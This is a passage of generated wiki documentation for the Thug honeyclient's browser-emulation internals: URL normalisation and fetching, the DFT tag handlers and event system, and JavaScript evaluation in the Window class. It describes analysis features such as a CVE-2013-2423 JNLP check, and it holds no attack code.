`HTTPSession` ([thug/DOM/HTTPSession.py:33]()) wraps a `requests.Session` and provides URL normalization, proxy configuration, and the low-level `fetch` method. It is instantiated once per analysis session by `ThugAPI.run_remote` or `ThugAPI.run_local` and registered as `log.HTTPSession`.

### URL Normalization

`normalize_url(window, url)` ([thug/DOM/HTTPSession.py:155-215]()) applies the following transformations in order:

1. Strip whitespace.
2. Pass through `data:` and `blob:` URIs unchanged.
3. Drop fragment-only `#anchor` references.
4. Optionally fix broken URLs (e.g. `http:/example.com`) if `broken_url` mode is enabled.
5. Resolve protocol-relative `//` URLs using the current window's scheme.
6. Percent-encode the URL, preserving safe characters.
7. Use `urllib.parse.urljoin` to resolve relative URLs against `log.last_url` or `window.url`.
8. Check for a registered `SchemeHandler` (e.g. `handle_hcp`, `handle_res`) and invoke it.

### Proxy Configuration

`__init_proxy` ([thug/DOM/HTTPSession.py:71-79]()) validates the scheme (`http`, `socks4`, `socks5`, `socks5h`) and verifies the proxy is reachable via a socket connection before attaching it to the `requests.Session`. If the proxy is unavailable and `raise_for_proxy` is set, a `ValueError` is raised; otherwise `sys.exit(0)` is called.

### The `fetch` Method

`HTTPSession.fetch(url, method, window, personality, headers, body)` ([thug/DOM/HTTPSession.py:274-334]()) is the low-level transport method. It is **not** called directly by DFT — it is called by `Navigator.fetch`.

Key behaviors:
- Checks `URLClassifier.filter(url)` and returns `None` if the URL is filtered.
- Handles `data:` and `blob:` URIs by delegating to DFT.
- Checks the `AsyncPrefetcher` cache first before making a real network request.
- Builds HTTP headers via `build_http_headers` ([thug/DOM/HTTPSession.py:228-249]()) — sets `User-Agent`, `Cache-Control`, `Accept-Language`, `Accept`, and `Referer`.
- Increments `self.filecount` and checks the threshold after a successful response.
- Invokes `log.WebTracking.inspect_response(response)` if web tracking is enabled.

Sources: [thug/DOM/HTTPSession.py:274-334](), [thug/DOM/HTTPSession.py:155-215](), [thug/DOM/HTTPSession.py:228-249]()

---

## Navigator — Browser Identity and Fetch Gateway

`Navigator` ([thug/DOM/Navigator.py:37]()) is the Python implementation of `window.navigator`. It holds the browser personality data and is the **primary fetch gateway used by DFT** — DFT always calls `self.window._navigator.fetch(...)`, never `HTTPSession.fetch` directly.

### Personality Properties

`Navigator` is constructed with a personality key (e.g. `"winxpie60"`). It reads the personality dictionary from `log.ThugOpts.Personality[personality]` and exposes standard `navigator.*` properties:

| JS Property | Python source |
|---|---|
| `navigator.userAgent` | `self.personality["userAgent"]` |
| `navigator.appName` | `self.personality["appName"]` |
| `navigator.platform` | `self.personality["platform"]` |
| `navigator.appVersion` | `self.personality["appVersion"]` |
| `navigator.cookieEnabled` | Always `True` |
| `navigator.onLine` | Always `True` |

Browser-specific properties (`oscpu`, `buildID`, `cpuClass`, `browserLanguage`, etc.) are added conditionally in the `__init_navigator_personality_*` methods.

Sources: [thug/DOM/Navigator.py:38-122](), [thug/DOM/Navigator.py:123-230]()

### The `fetch` Method

`Navigator.fetch(url, method, headers, body, redirect_type, params, snippet, disable_download_prevention)` ([thug/DOM/Navigator.py:283-459]()) is the high-level fetch interface consumed by DFT and Window. It performs:

1. **URL classification** via `log.URLClassifier.classify(url)`.
2. **Guard checks**: `no_fetch` flag, `about:blank` detection, URL normalization.
3. **Redirect loop detection**: counts how many times a `(url, last_url)` pair has been seen in `log.ThugLogging.redirections`; aborts after 10 occurrences.
4. **Connection logging**: calls `log.ThugLogging.log_connection(last_url, url, redirect_type)` and `log.ThugLogging.add_behavior_warn(...)`.
5. **Threshold check** via `log.HTTPSession.threshold_expired(url)`.
6. **Actual fetch** via `log.HTTPSession.fetch(url, method, self._window, self.userAgent, headers, body)`.
7. **Post-fetch processing**: computes MD5, SHA-256, ssdeep hashes; calls `log.ThugLogging.log_location`, `log.ThugLogging.log_file`, `log.ThugLogging.Screenshot.run`.
8. **MIME dispatch**: looks up a handler via `log.MIMEHandler.get_handler(ctype)` and invokes it if found.

Sources: [thug/DOM/Navigator.py:283-459]()

---

## Collaboration Diagram

The following diagram maps the full call chain from DFT encountering a `<script src="...">` tag to content being processed.

**Data flow: `<script src>` processing**

```mermaid
flowchart TD
  A["DFT.handle_script(script)"]
  B["DFT.handle_external_javascript(script)"]
  C["Navigator.fetch(src, redirect_type='script src')"]
  D["URLClassifier.classify(url)"]
  E["HTTPSession.normalize_url(window, url)"]
  F["ThugLogging.log_connection(last_url, url)"]
  G["HTTPSession.fetch(url, ..., personality=userAgent)"]
  H["build_http_headers(window, personality, headers)"]
  I["requests.Session.get(url, headers=..., timeout=...)"]
  J["ThugLogging.log_location(url, data)"]
  K["MIMEHandler.get_handler(ctype)"]
  L["Window.evalScript(response.text, tag=script)"]

  A --> B
  B --> C
  C --> D
  C --> E
  C --> F
  C --> G
  G --> H
  G --> I
  I -->|"response"| G
  G -->|"response"| C
  C --> J
  C --> K
  K -->|"no handler for text/javascript"| C
  C -->|"response"| B
  B --> L
```

Sources: [thug/DOM/DFT.py:778-814](), [thug/DOM/Navigator.py:283-459](), [thug/DOM/HTTPSession.py:228-334](), [thug/DOM/Window.py:1037-1100]()

---

## Shared State via `log`

All four components avoid direct cross-imports by reading and writing attributes on the `log` object (Python's `logging.getLogger("Thug")`). This is the de facto dependency injection container for the engine.

| `log` attribute | Set by | Consumed by |
|---|---|---|
| `log.ThugOpts` | `ThugAPI.__init_core` | All components |
| `log.HTTPSession` | `ThugAPI.run_remote` / `run_local` | `Navigator.fetch`, `DFT` |
| `log.DFT` | `DFT.__init__` | `HTTPSession.fetch` (for data/blob URIs) |
| `log.JSEngine` | `ThugAPI.__init_jsengine` | `Window.context` |
| `log.MIMEHandler` | `ThugAPI.__init_core` | `Navigator.fetch`, `Window.__init__` |
| `log.ThugLogging` | `ThugAPI.log_init` | `Navigator.fetch`, `DFT`, `Window` |
| `log.URLClassifier` | `ThugAPI.__init_classifiers` | `HTTPSession.fetch`, `Navigator.fetch` |
| `log.JSClassifier` | `ThugAPI.__init_classifiers` | `Window.evalScript` |
| `log.PyHooks` | `ThugAPI.__init_pyhooks` | `DFT._init_pyhooks` |
| `log.last_url` | `Navigator.fetch` | `HTTPSession.normalize_url`, `DFT` |

Sources: [thug/ThugAPI/ThugAPI.py:77-128](), [thug/DOM/HTTPSession.py:274-334](), [thug/DOM/Navigator.py:283-459]()

---

# Page: Dynamic Feature Tracking (DFT)

# Dynamic Feature Tracking (DFT)

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [thug/DOM/DFT.py](thug/DOM/DFT.py)
- [thug/DOM/HTTPSession.py](thug/DOM/HTTPSession.py)
- [thug/DOM/Navigator.py](thug/DOM/Navigator.py)
- [thug/DOM/W3C/Core/Attr.py](thug/DOM/W3C/Core/Attr.py)
- [thug/DOM/W3C/Core/CharacterData.py](thug/DOM/W3C/Core/CharacterData.py)
- [thug/DOM/W3C/Core/Document.py](thug/DOM/W3C/Core/Document.py)
- [thug/DOM/W3C/Core/DocumentFragment.py](thug/DOM/W3C/Core/DocumentFragment.py)
- [thug/DOM/W3C/Core/DocumentType.py](thug/DOM/W3C/Core/DocumentType.py)
- [thug/DOM/W3C/Core/Element.py](thug/DOM/W3C/Core/Element.py)
- [thug/DOM/W3C/Core/EntityReference.py](thug/DOM/W3C/Core/EntityReference.py)
- [thug/DOM/W3C/Core/NamedNodeMap.py](thug/DOM/W3C/Core/NamedNodeMap.py)
- [thug/DOM/W3C/Core/Node.py](thug/DOM/W3C/Core/Node.py)
- [thug/DOM/W3C/Core/ProcessingInstruction.py](thug/DOM/W3C/Core/ProcessingInstruction.py)
- [thug/DOM/W3C/Events/EventTarget.py](thug/DOM/W3C/Events/EventTarget.py)
- [thug/DOM/W3C/HTML/HTMLDocument.py](thug/DOM/W3C/HTML/HTMLDocument.py)
- [thug/DOM/Window.py](thug/DOM/Window.py)

</details>



## Purpose and Scope

The DFT class (`thug/DOM/DFT.py`) is the central DOM traversal engine in Thug. It walks a BeautifulSoup parse tree, dispatches per-tag handlers, fires browser events, and coordinates network fetches initiated by HTML content. Every analysis session runs through DFT once per page, recursively when frames or forms generate new pages.

This document focuses on the `DFT` class internals — its initialization, tag handlers, event system, URI handling, and the `run_dft` main loop. For how DFT integrates with the JavaScript execution pipeline, see page [4.2](#4.2). For how network requests are executed after DFT triggers them, see page [4.3](#4.3).

---

## Architecture Overview

The `DFT` class is instantiated by `Window` (see page [4.2](#4.2)) and is referenced globally via `log.DFT`. It holds a reference to the current `Window`, which in turn holds the parsed `HTMLDocument`. Tag-specific `handle_*` methods are called either during the main `run_dft` traversal or directly from `HTMLDocument.write()` as the DOM is mutated by JavaScript.

**DFT Initialization and Key Relationships**

```mermaid
graph TD
    W["Window"]
    DFT["DFT\n(thug/DOM/DFT.py)"]
    AP["AsyncPrefetcher\n(thug/DOM/AsyncPrefetcher.py)"]
    DOC["HTMLDocument\n(doc)"]
    LOG["log.DFT\n(global reference)"]
    PH["log.PyHooks\n(DFT hooks)"]

    W -->|"creates and holds"| DFT
    DFT -->|"window.doc.DFT = self"| DOC
    DFT -->|"log.DFT = self"| LOG
    DFT -->|"AsyncPrefetcher(window)"| AP
    DFT -->|"_init_pyhooks()"| PH
```

Sources: [thug/DOM/DFT.py:96-107]()

---

## Initialization

`DFT.__init__` accepts a `Window` instance and optional `forms` list (used when recursing into form submissions). It performs three setup tasks:

| Step | Method | Purpose |
|------|--------|---------|
| Set references | direct assignment | Stores `self.window`, sets `self.window.doc.DFT = self`, `log.DFT = self` |
| Event setup | `_init_events()` | Builds `handled_events`, `handled_on_events`, `listeners`, `dispatched_events` |
| Hook setup | `_init_pyhooks()` | Dynamically attaches `DFT`-scoped PyHooks as bound methods named `<label>_hook` |

The `_init_events` method always includes `["load", "mousemove"]` as the base `handled_events` list, then appends any additional events from `log.ThugOpts.events`. The `_on_events` attribute combines `window_on_events` and `window_on_storage_events` for use in `HTMLDocument.__getattr__` filtering.

Sources: [thug/DOM/DFT.py:96-133]()

---

## The run_dft Main Loop

`run_dft` is the entry point for traversing a page. It is called once per page by `Window`, and recursively by `do_handle_form` and frame/iframe handlers when sub-documents are created. It iterates over all tags in the document using BeautifulSoup's tree traversal and calls the appropriate `handle_<tagname>` method for each node.

After tag traversal completes, `run_dft` fires the accumulated event queue — window events first (e.g., `onload`), then document events, then element events.

**run_dft Execution Flow**

```mermaid
flowchart TD
    START(["run_dft(window, forms=[])"])
    ASYNC["async_prefetcher.prefetch()\nfor tags in async_prefetch_tags\n(script, img)"]
    TRAVERSE["Iterate BeautifulSoup tree\nfor each tag: call handle_{name}"]
    SCRIPT["handle_script()"]
    OBJ["handle_object()"]
    EMBED["handle_embed()"]
    APPLET["handle_applet()"]
    FRAME["handle_frame() / handle_iframe()"]
    FORM["do_handle_form()"]
    META["handle_meta()"]
    LINK["handle_link()"]
    IMG["handle_img()"]
    ANCHOR["handle_a()"]
    EVTS["Fire window events\nhandle_window_event(onevt)\nfor onevt in handled_on_events"]
    DOCEVTS["Fire document events\nhandle_document_event(onevt)"]
    ELEMEVTS["Fire element events\nhandle_element_event(evt)\nfor evt in handled_events"]
    END(["Done"])

    START --> ASYNC
    ASYNC --> TRAVERSE
    TRAVERSE --> SCRIPT & OBJ & EMBED & APPLET & FRAME & FORM & META & LINK & IMG & ANCHOR
    SCRIPT & OBJ & EMBED & APPLET & FRAME & FORM & META & LINK & IMG & ANCHOR --> EVTS
    EVTS --> DOCEVTS --> ELEMEVTS --> END
```

Sources: [thug/DOM/DFT.py:96-104](), [thug/DOM/DFT.py:715-728](), [thug/DOM/DFT.py:959-1021]()

---

## Per-Tag Handlers

### `<script>` — `handle_script`

`handle_script` is the most complex handler. It first determines the scripting language via `get_script_handler`, which examines `language` and `type` attributes, then dispatches to the appropriate sub-handler:

**Script Handler Dispatch**

```mermaid
flowchart TD
    HS["handle_script(script)"]
    GSH["get_script_handler(script)\nreads language / type attr"]
    JS["handle_javascript(script)"]
    JSC["handle_jscript(script)"]
    JSCE["handle_jscript_compact(script)"]
    JSENC["handle_jscript_encode(script)"]
    VBS["handle_vbscript(script)"]
    NOSCRIPT["handle_noscript(script)"]

    HS --> GSH
    GSH -->|"javascript / none"| JS
    GSH -->|"jscript"| JSC
    GSH -->|"jscript.compact"| JSCE
    GSH -->|"jscript.encode"| JSENC
    GSH -->|"vbs / vbscript / visualbasic"| VBS
    GSH -->|"noscript"| NOSCRIPT
```

Sources: [thug/DOM/DFT.py:662-686](), [thug/DOM/DFT.py:715-728]()

`handle_javascript` coordinates:
1. Calls `handle_external_javascript` if a `src` attribute is present — fetches the external file and creates a new `script` element via `document.createElement`.
2. Extracts inline text with `script.get_text()` and calls `window.evalScript(js, tag=script)` for inline scripts.
3. After execution, calls `log.ThugLogging.Shellcode.check_shellcodes()` and `check_anchors()`.

`handle_jscript_encode` decodes JScript.Encode obfuscation via `JScriptEncode` before evaluation.

`handle_vbscript_text` logs the VBS as a file, runs `log.VBSClassifier.classify()`, and uses a regex to extract any embedded HTTP URLs for fetching.

Sources: [thug/DOM/DFT.py:862-932]()

---

### `<object>` — `handle_object`

Handles plugin invocation. Key behaviors:

- Calls `do_handle_params` to collect all `<param>` children.
- Fetches `codebase` URL if present.
- Fetches `data` URL if present and not a data URI.
- On IE personalities only: instantiates `_ActiveXObject(self.window, classid, "id")` if `classid` is set, and binds the resulting object to both `window` and `window.doc` using the element's `id`.
- Calls `check_small_element` to log suspiciously small invisible objects (a common exploit technique).

Sources: [thug/DOM/DFT.py:577-631]()

---

### `<embed>` — `handle_embed`

Fetches the `src` or `data` attribute URL. Sets appropriate request headers based on `type`:

| `type` value contains | Header set |
|---|---|
| `java` | `User-Agent: <javaUserAgent>` |
| `flash` | `x-flash-version: <shockwaveFlash>` |

Data URIs in the `src` attribute are handled inline via `_handle_data_uri`.

Sources: [thug/DOM/DFT.py:1026-1064]()

---

### `<applet>` — `handle_applet`

Processes `<param>` children via `do_handle_params`, then fetches the `archive` JAR file with:
- `Content-type: application/x-java-archive`
- `User-Agent: <javaUserAgent>` (if the personality has a Java user agent)

Sources: [thug/DOM/DFT.py:1066-1090]()

---

### `<form>` — `do_handle_form`

1. Normalizes the `action` URL via `log.HTTPSession.normalize_url`.
2. Collects `<input name=... value=...>` children into a payload dict.
3. Fetches the action URL with the form method (GET or POST) and `Content-Type: application/x-www-form-urlencoded`.
4. If the response is HTML (not handled by a MIME handler), opens a new `Window` via `do_window_open` and calls `run_dft` recursively.

Sources: [thug/DOM/DFT.py:959-1021]()

---

### `<meta>` — `handle_meta`

Handles two cases:
- `name="generator"` → logs a behavior warning with the generator content.
- `http-equiv` attribute → delegates to `handle_meta_http_equiv`, which processes `refresh` (meta-redirect), `content-type`, and `x-ua-compatible` (IE document mode selection).

Sources: [thug/DOM/DFT.py:1092-1108]()

---

### `do_handle_params` — Shared Parameter Processing

Used by `handle_object` and `handle_applet`. Iterates all child elements and:
- Collects `<param name=... value=...>` into a dict.
- Calls `handle_embed` for any nested `<embed>` children.
- Fetches `filename` and `movie` params directly.
- Fetches other params whose values look like HTTP URLs or match `jnlp_href`.
- If a JNLP response is detected, calls `_handle_jnlp` to parse and fetch JAR files.
- Calls `do_handle_params_source`, `do_handle_params_data`, and `do_handle_params_archive` for those specific param keys.

Sources: [thug/DOM/DFT.py:440-541]()

---

### Summary of All Tag Handlers

| Method | Tag(s) | Key Action |
|--------|--------|-----------|
| `handle_script` | `<script>` | Language dispatch → `evalScript` or external fetch |
| `handle_object` | `<object>` | Param fetch, ActiveX instantiation |
| `handle_embed` | `<embed>` | Fetch `src`/`data`, set MIME headers |
| `handle_applet` | `<applet>` | Fetch JAR archive |
| `handle_frame` | `<frame>` | Fetch `src`, create sub-window + DFT |
| `handle_iframe` | `<iframe>` | Fetch `src`, create sub-window + DFT |
| `do_handle_form` | `<form>` | Submit form, recurse DFT on response |
| `handle_meta` | `<meta>` | Generator log, meta-refresh, X-UA-Compatible |
| `handle_a` | `<a>` | Record anchor for later `check_anchors` |
| `handle_link` | `<link>` | Fetch stylesheet or prefetch href |
| `handle_img` | `<img>` | Fetch `src`, OCR/screenshot integration |
| `handle_param` | `<param>` | Logging only; params collected by `do_handle_params` |
| `handle_noscript` | `<noscript>` | Features counter increment |
| `handle_html` | `<html>` | Features counter increment |
| `handle_head` | `<head>` | Features counter increment |
| `handle_title` | `<title>` | Features counter increment |
| `handle_body` | `<body>` | Features counter increment |

Sources: [thug/DOM/DFT.py:577-1108]()

---

## Event System

The DFT event system models the browser event lifecycle. It tracks which events have been dispatched via `dispatched_events` (a set) to prevent duplicate firing.

**Event Dispatching Flow**

```mermaid
flowchart LR
    HWE["handle_window_event(onevt)\nReads window.on{evt} attr\nor eval window.onevt in JS context"]
    HDE["handle_document_event(onevt)\nReads doc.on{evt} attr\nIterates doc.tag._listeners"]
    HEE["handle_element_event(evt)\nIterates self.listeners list\ncalls elem._node.dispatchEvent()"]
    REH["run_event_handler(handler, evtObject)\nIE < 9: window.event = evtObject; handler()\nElse: handler.apply(evtObject.currentTarget)"]
    DISP["dispatched_events\n(set — prevents duplicate firing)"]

    HWE --> REH
    HDE --> REH
    HEE --> REH
    REH --> DISP
```

Sources: [thug/DOM/DFT.py:163-230]()

### Event Categories

| Category | Class attribute | Example events |
|---|---|---|
| Window events | `window_events` | `load`, `unload`, `resize`, `blur`, `focus`, `hashchange` |
| Window storage | `window_storage_events` | `storage` |
| User detection | `user_detection_events` | `mousemove`, `scroll` |

`handled_events` always starts with `["load", "mousemove"]`, augmented by `log.ThugOpts.events`. The `on`-prefixed versions are kept in `handled_on_events` and used for attribute matching.

Sources: [thug/DOM/DFT.py:59-92](), [thug/DOM/DFT.py:108-118]()

### Event Handler Resolution

`get_event_handler` resolves a handler from three possible sources:

1. A string → compiled via `build_event_handler` (wraps code in a browser-appropriate function with `document` and `this.form` in scope)
2. A JS function object → used directly
3. A Python attribute lookup on `context.locals`

IE and non-IE personalities differ in the function signature produced by `_build_event_handler`: IE creates `function()` (no argument), others create `function(event)`.

Sources: [thug/DOM/DFT.py:262-299]()

### Listener Registration

`set_event_listeners` is called for each DOM element and:
- Reads `on*` properties from `elem._node` and calls `attach_event`.
- Reads `elem._listeners` (set by `addEventListener`) and appends matching entries to `self.listeners`.

`attach_event` routes body-element events matching `window_on_events` to `setattr(self.window, evt, handler)` rather than the element node.

Sources: [thug/DOM/DFT.py:301-349]()

---

## Data URI and Blob URI Handling

The `_handle_data_uri` and `_handle_blob_uri` methods are called both from within DFT tag handlers and externally from `HTTPSession.fetch` (via `log.DFT._handle_data_uri(url)`).

**Data URI Handling Path**

```mermaid
flowchart TD
    FETCH["HTTPSession.fetch(url)"]
    CHECK_DATA["HTTPSession.is_data_uri(url)\nurl.lower().startswith('data:')"]
    CHECK_BLOB["HTTPSession.is_blob_uri(url)\nurl.lower().startswith('blob:')"]
    HANDLE_DATA["log.DFT._handle_data_uri(url)\nDecode base64 or percent-encoded payload\nDispatch to MIME handler or evalScript"]
    HANDLE_BLOB["log.DFT._handle_blob_uri(url)\nLook up registered blob URL in window context"]
    NORMAL["Normal HTTP fetch path"]

    FETCH --> CHECK_DATA
    CHECK_DATA -->|"True"| HANDLE_DATA
    CHECK_DATA -->|"False"| CHECK_BLOB
    CHECK_BLOB -->|"True"| HANDLE_BLOB
    CHECK_BLOB -->|"False"| NORMAL
```

Sources: [thug/DOM/HTTPSession.py:274-286](), [thug/DOM/DFT.py:765-788]()

`handle_data_javascript` handles the case of a `<script src="data:...">` tag: it decodes the data URI payload and sets it as the `text` property of a new script element.

---

## JNLP Handling

`_handle_jnlp` is triggered when a param value returns a JNLP response. It:
1. Parses the JNLP XML with BeautifulSoup.
2. Logs a `[JNLP Detected]` behavior event.
3. For each `<param>` checks for CVE-2013-2423 (`__applet_ssv_validated = true`) via `_check_jnlp_param`.
4. Fetches each `<jar href=...>` with a `javaWebStartUserAgent` header.

Sources: [thug/DOM/DFT.py:386-438]()

---

## Features Logging

When `log.ThugOpts.features_logging` is enabled, DFT increments feature counters throughout traversal. These counters are used for machine-learning-based analysis of page behavior.

| Tracked Feature | Method |
|---|---|
| Object tags encountered | `log.ThugLogging.Features.increase_object_count()` |
| Embed tags | `log.ThugLogging.Features.increase_embed_count()` |
| URL fetches initiated | `log.ThugLogging.Features.increase_url_count()` |
| Inline JS character count | `add_inline_javascript_characters_count()` |
| External JS character count | `add_external_javascript_characters_count()` |
| VBScript inline count | `increase_inline_vbscript_count()` |
| `document.write` calls | `increase_document_write_count()` (via HTMLDocument) |
| Strings like `iframe` in scripts | `add_iframe_string_count()` |

Sources: [thug/DOM/DFT.py:816-856]()

---

## Integration with HTMLDocument.write

When JavaScript calls `document.write()`, `HTMLDocument.write` in [thug/DOM/W3C/HTML/HTMLDocument.py:383-470]() parses the injected HTML string and calls `handle_{name}` directly on `self._win.doc.DFT` for each resulting tag. This means DFT handles dynamically injected content in the same way it handles statically parsed content.

Sources: [thug/DOM/W3C/HTML/HTMLDocument.py:438-469]()

---

## PyHooks Extensibility

`_init_pyhooks` reads DFT-scoped hooks from `log.PyHooks.get("DFT", None)`. Each registered hook is bound as a method named `<label>_hook` on the DFT instance. Handlers in DFT check for these hooks at specific points:

- `do_handle_params_hook` — called after params are collected in `do_handle_params`
- `do_handle_vbscript_text_hook` — called in `handle_vbscript_text`; if it returns truthy, URL fetching is skipped

Sources: [thug/DOM/DFT.py:120-132](), [thug/DOM/DFT.py:467-469](), [thug/DOM/DFT.py:918-920]()

---

## Async Prefetching

`AsyncPrefetcher` is instantiated in `DFT.__init__` and is consulted by `HTTPSession.fetch`. Tags listed in `async_prefetch_tags` (`["script", "img"]`) can have their network responses pre-fetched before the synchronous traversal reaches them, if the `--async-prefetch` option is active.

Sources: [thug/DOM/DFT.py:94](), [thug/DOM/DFT.py:102](), [thug/DOM/HTTPSession.py:299-306]()

---

# Page: Window and JavaScript Execution

# Window and JavaScript Execution

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [thug/DOM/CCInterpreter.py](thug/DOM/CCInterpreter.py)
- [thug/DOM/ClipboardData.py](thug/DOM/ClipboardData.py)
- [thug/DOM/Console.py](thug/DOM/Console.py)
- [thug/DOM/Crypto.py](thug/DOM/Crypto.py)
- [thug/DOM/DFT.py](thug/DOM/DFT.py)
- [thug/DOM/External.py](thug/DOM/External.py)
- [thug/DOM/HTTPSession.py](thug/DOM/HTTPSession.py)
- [thug/DOM/History.py](thug/DOM/History.py)
- [thug/DOM/JSClass.py](thug/DOM/JSClass.py)
- [thug/DOM/JSEngine.py](thug/DOM/JSEngine.py)
- [thug/DOM/MimeType.py](thug/DOM/MimeType.py)
- [thug/DOM/MimeTypes.py](thug/DOM/MimeTypes.py)
- [thug/DOM/Navigator.py](thug/DOM/Navigator.py)
- [thug/DOM/Personality.py](thug/DOM/Personality.py)
- [thug/DOM/Plugin.py](thug/DOM/Plugin.py)
- [thug/DOM/SchemeHandler.py](thug/DOM/SchemeHandler.py)
- [thug/DOM/Screen.py](thug/DOM/Screen.py)
- [thug/DOM/UserProfile.py](thug/DOM/UserProfile.py)
- [thug/DOM/Window.py](thug/DOM/Window.py)
- [thug/conf/scripts/atob.js](thug/conf/scripts/atob.js)
- [thug/conf/scripts/btoa.js](thug/conf/scripts/btoa.js)

</details>



## Purpose and Scope

This page documents the `Window` class (`thug/DOM/Window.py`) — the Python object that serves as the JavaScript global context (`window`) during analysis. It covers how JavaScript strings are classified and executed via `evalScript`, how timer callbacks (`setTimeout`/`setInterval`) are managed, how new browsing contexts are created for popups and frames, and how `Window` delegates DOM traversal back to `DFT`.

For the DFT traversal engine that invokes `evalScript` and creates child windows, see [4.1](#4.1). For the V8 engine wrapper that `Window` uses for context initialization, see [4.4](#4.4). For browser personality profiles that drive per-browser differences in `Window`, see [5.1](#5.1).

---

## Class Hierarchy and Core Relationships

`Window` extends `JSClass`, giving it JavaScript-compatible property accessor semantics. Every analysis session has at least one `Window` instance, created by `DFT` during document traversal.

**Diagram: Window class relationships**

```mermaid
classDiagram
    class JSClass {
        +__properties__
        +__methods__
        +__watchpoints__
        +toString()
        +hasOwnProperty()
        +__defineGetter__()
        +__defineSetter__()
    }

    class Window {
        +url
        +doc
        +timers
        +_navigator
        +_location
        +_history
        +_screen
        +_personality
        +context : JSContext
        +evalScript(script, tag)
        +eval(script)
        +open(url, name, features)
        +setTimeout(f, delay)
        +setInterval(f, delay)
        +clearTimeout(id)
        +clearInterval(id)
        +alert(text)
        +confirm(text)
        +prompt(text)
        -__init_window_personality()
        -__getattr__(key)
    }

    class Timer {
        +max_loops : 3
        +max_timers : 16
        +window
        +code
        +delay
        +repeat
        +loops
        +start()
        +stop()
        +execute()
    }

    class Navigator {
        +fetch(url, ...)
        +userAgent
    }

    class Location {
        +href
    }

    class History {
        +go(n)
        +back()
        +forward()
    }

    class Screen {
        +width
        +height
        +colorDepth
    }

    JSClass <|-- Window
    Window *-- Timer : "timers[]"
    Window --> Navigator : "_navigator"
    Window --> Location : "_location"
    Window --> History : "_history"
    Window --> Screen : "_screen"
```

Sources: [thug/DOM/Window.py:56-182](), [thug/DOM/JSClass.py:5-82]()

---

## Construction

`Window.__init__` accepts the following key parameters:

| Parameter | Purpose |
|---|---|
| `url` | The URL this window represents |
| `dom_or_doc` | Either a `bs4.BeautifulSoup` tree or an existing W3C document object |
| `navigator` | Optional pre-existing `Navigator`; created fresh if `None` |
| `personality` | Browser profile key (e.g. `"winxpie60"`, `"firefox40"`) |
| `parent` | Parent `Window` for frames; defaults to `self` |
| `opener` | Reference to the window that opened this one |
| `screen` | `Screen` instance; created at 800×600×32 if omitted |
| `top` | Top-level window reference; defaults to `self` |

Key initialization steps (in order):

1. `w3c.getDOMImplementation(dom_or_doc)` wraps the BeautifulSoup tree into a W3C document.
2. `self.doc.window = self` and `self.doc.contentWindow = self` link the document back to the window.
3. All entries from `w3c_bindings` are attached as window attributes.
4. `Navigator(personality, self)` is created if no navigator was passed.
5. `Location(self)` and `History(self)` are created; history is shared with parent if one exists.
6. `__init_window_personality()` runs browser-specific setup.
7. `log.MIMEHandler.window = self` registers this window as the active MIME handler target.

Sources: [thug/DOM/Window.py:120-182]()

---

## Browser Personality Initialization

After construction, `__init_window_personality()` dispatches to one of four private methods based on the active personality. Each method attaches browser-specific attributes and conditionally exposes APIs based on `browserMajorVersion`.

**Diagram: Personality initialization dispatch**

```mermaid
flowchart TD
    A["__init_window_personality()"]
    A --> B{"isIE()?"}
    B -->|"yes"| C["__init_window_personality_IE()"]
    B -->|"no"| D{"isFirefox()?"}
    D -->|"yes"| E["__init_window_personality_Firefox()"]
    D -->|"no"| F{"isChrome()?"}
    F -->|"yes"| G["__init_window_personality_Chrome()"]
    F -->|"no"| H{"isSafari()?"}
    H -->|"yes"| I["__init_window_personality_Safari()"]

    C --> C1["ActiveXObject\nWScript\nexecScript\nattachEvent/detachEvent\nClipboardData\nExternal\nDOMParser (IE>=8)\nlocalStorage (IE>=8)"]
    E --> E1["DOMParser\nXMLHttpRequest\naddEventListener\nCrypto\nSidebar\nComponents\nlocalStorage\nURL (FF>18)\nMap (FF>12)"]
    G --> G1["DOMParser\nXMLHttpRequest\naddEventListener\nchrome\nclientInformation\nlocalStorage\nURL (Chrome>18)"]
    I --> I1["DOMParser\nXMLHttpRequest\naddEventListener\nlocalStorage\nURL (Safari>13)"]
```

Notable IE-specific setup in `__init_window_personality_IE`:

- Sets `log.ThugOpts.activex_ready = False` before setup, then `True` after — gates ActiveX object instantiation.
- Attaches `self.ActiveXObject = self._do_ActiveXObject`.
- Creates `self.WScript = _ActiveXObject(self, "WScript.Shell")`.
- Exposes `execScript = self._execScript` for IE versions < 11.

Sources: [thug/DOM/Window.py:832-1016]()

---

## JavaScript Execution Pipeline

### Context Initialization

The `context` property is lazily initialized on first access:

```
Window.context (property)
  └── if "_context" not in self.__dict__:
        log.JSEngine.init_context(self)   # creates V8.JSContext(window)
        self._context = log.JSEngine.context
```

`log.JSEngine.init_context(self)` is a call into `JSEngine.init_context`, which creates the V8 context with `window` as the global object, loads utility scripts (`thug.js`, `atob.js`, `btoa.js`, etc.), configures builtins, and runs JS hooks. This means the first time any script execution is triggered for a `Window`, the full V8 environment is bootstrapped with this `Window` as the global scope.

Sources: [thug/DOM/Window.py:1028-1035](), [thug/DOM/JSEngine.py:243-246]()

### `eval` and `evalScript`

**`eval(script)`** [thug/DOM/Window.py:1018-1026]():
- Logs the script as a code snippet with `relationship="eval argument"` and `check=True` (triggering JSInspector classification).
- Calls `evalScript(script)`.

**`evalScript(script, tag=None)`** [thug/DOM/Window.py:1037-1053]():

1. Classifies the script with `log.JSClassifier.classify(url, script)`.
2. Logs the code snippet via `log.ThugLogging.add_code_snippet(...)` if `code_logging` is on.
3. *(in the untruncated portion)* Runs the IE `CCInterpreter` to expand conditional comment directives when the personality is IE.
4. Executes the script inside `with self.context as ctx: ctx.eval(script)`.
5. Returns 0 on success, catches exceptions and logs them as warnings.

**Diagram: evalScript execution flow**

```mermaid
flowchart TD
    CALLER["DFT.handle_javascript()\nor Window.eval()"]
    ES["Window.evalScript(script, tag)"]
    CLS["log.JSClassifier.classify(url, script)"]
    LOG["log.ThugLogging.add_code_snippet()"]
    CC{"isIE()?"}
    CCI["CCInterpreter.run(script)"]
    CTX["with self.context as ctx\nctx.eval(script)"]
    ERR["log.warning(...)\nreturn 0"]
    RET["return result"]

    CALLER --> ES
    ES --> CLS
    CLS --> LOG
    LOG --> CC
    CC -->|"yes"| CCI
    CC -->|"no"| CTX
    CCI --> CTX
    CTX -->|"success"| RET
    CTX -->|"exception"| ERR
```

Sources: [thug/DOM/Window.py:1018-1053](), [thug/DOM/CCInterpreter.py:32-64]()

### `__getattr__` Fallback

